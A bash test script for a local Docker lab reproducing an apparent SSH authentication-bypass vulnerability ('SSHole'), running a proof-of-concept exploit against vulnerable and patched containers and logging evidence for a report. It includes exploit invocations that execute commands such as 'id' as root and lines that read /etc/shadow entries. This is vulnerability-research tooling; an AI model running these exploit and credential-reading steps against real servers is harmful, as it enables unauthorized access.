#!/usr/bin/env bash
# Full test matrix for the CVE-2026-123158 lab.
# Runs the PoC against BOTH environments and captures one evidence log
# for the project report. Expect ~2 minutes.
#
# Usage: ./tests/run_tests.sh   (from the repo root; lab must be up:
#         docker compose up -d --build)
set -uo pipefail

cd "$(dirname "$0")/.."
PY=.venv/bin/python
POC="$PY poc/exploit.py"
EVID="evidence/test-run-$(date +%Y%m%d-%H%M%S).log"
mkdir -p evidence

VULN_PORT=2222
PATCH_PORT=2223

run() {
  echo
  echo "=============================================================="
  echo "== $*"
  echo "=============================================================="
  "$@"
}

{
echo "############################################################"
echo "# CVE-2026-123158 (SSHole) lab test run — $(date -u +%FT%TZ)"
echo "# host: $(uname -srmo)  docker: $(docker --version)"
echo "############################################################"

run docker ps --filter name=sshole --format "table {{.Names}}\t{{.Image}}\t{{.Status}}\t{{.Ports}}"

echo
echo "================ ENVIRONMENT PRECONDITIONS ==============="
for c in sshole-vulnerable sshole-patched; do
  echo "--- container: $c ---"
  run docker exec "$c" sh -c 'cat /etc/alpine-release; apk list -I openssh openssh-server openssh-client 2>/dev/null; ssh -V 2>&1'
  echo "  PAM linkage check (expect no libpam lines):"
  run docker exec "$c" sh -c 'ldd /usr/sbin/sshd 2>/dev/null | grep -i pam || echo "  (none — built without PAM)"'
  echo "  /etc/shadow (lab accounts):"
  run docker exec "$c" sh -c 'grep -E "^(root|donor|victim):" /etc/shadow'
  echo "  effective sshd auth config:"
  run docker exec "$c" sh -c 'sshd -T 2>/dev/null | grep -Ei "passwordauth|permitempty|permitroot|maxauthtries" || true'
done

echo
echo "================ VULNERABLE TARGET (127.0.0.1:$VULN_PORT) ==============="
run $POC --port $VULN_PORT --user victim --mode check -v
run $POC --port $VULN_PORT --user victim --mode exploit -v --cmd 'id; uname -a; cat /etc/alpine-release'
run $POC --port $VULN_PORT --user victim --mode exploit -v --prime-short
run $POC --port $VULN_PORT --user victim --mode exploit -v --size 257
run $POC --port $VULN_PORT --user victim --mode exploit -v --size 1024
run $POC --port $VULN_PORT --user victim --mode exploit -v --size 256
run $POC --port $VULN_PORT --user victim --mode exploit -v --size 1025
run $POC --port $VULN_PORT --user root   --mode exploit -v --cmd 'id'
run $POC --port $VULN_PORT --user victim --mode scan
run $POC --port $VULN_PORT --mode controls

echo
echo "================ PATCHED TARGET (127.0.0.1:$PATCH_PORT) ==============="
echo "NOTE: PerSourcePenalties is disabled on the patched image (see its"
echo "Dockerfile) so the rate limiter does not mask the auth-logic results;"
echo "the scan still runs last to keep the evidence log readable."
run $POC --port $PATCH_PORT --user victim --mode check -v
run $POC --port $PATCH_PORT --user victim --mode exploit -v --cmd 'id'
run $POC --port $PATCH_PORT --user root   --mode exploit -v --cmd 'id'
run $POC --port $PATCH_PORT --mode controls
run $POC --port $PATCH_PORT --user victim --mode scan

echo
echo "================ STOCK SSH CLIENT REPRO (no python) ==============="
run sh poc/repro_ssh.sh $VULN_PORT victim || true

echo
echo "================ SSHD SERVER LOGS (evidence) ==============="
echo "--- sshole-vulnerable (last 60) ---"
docker logs sshole-vulnerable 2>&1 | grep -Ei "accepted|failed|invalid|error|banner" | tail -60
echo "--- sshole-patched (last 40) ---"
docker logs sshole-patched 2>&1 | grep -Ei "accepted|failed|invalid|error|banner" | tail -40

echo
echo "############################################################"
echo "# done — $(date -u +%FT%TZ)"
echo "############################################################"
} 2>&1 | tee "$EVID"

echo
echo "[*] evidence saved to $EVID"
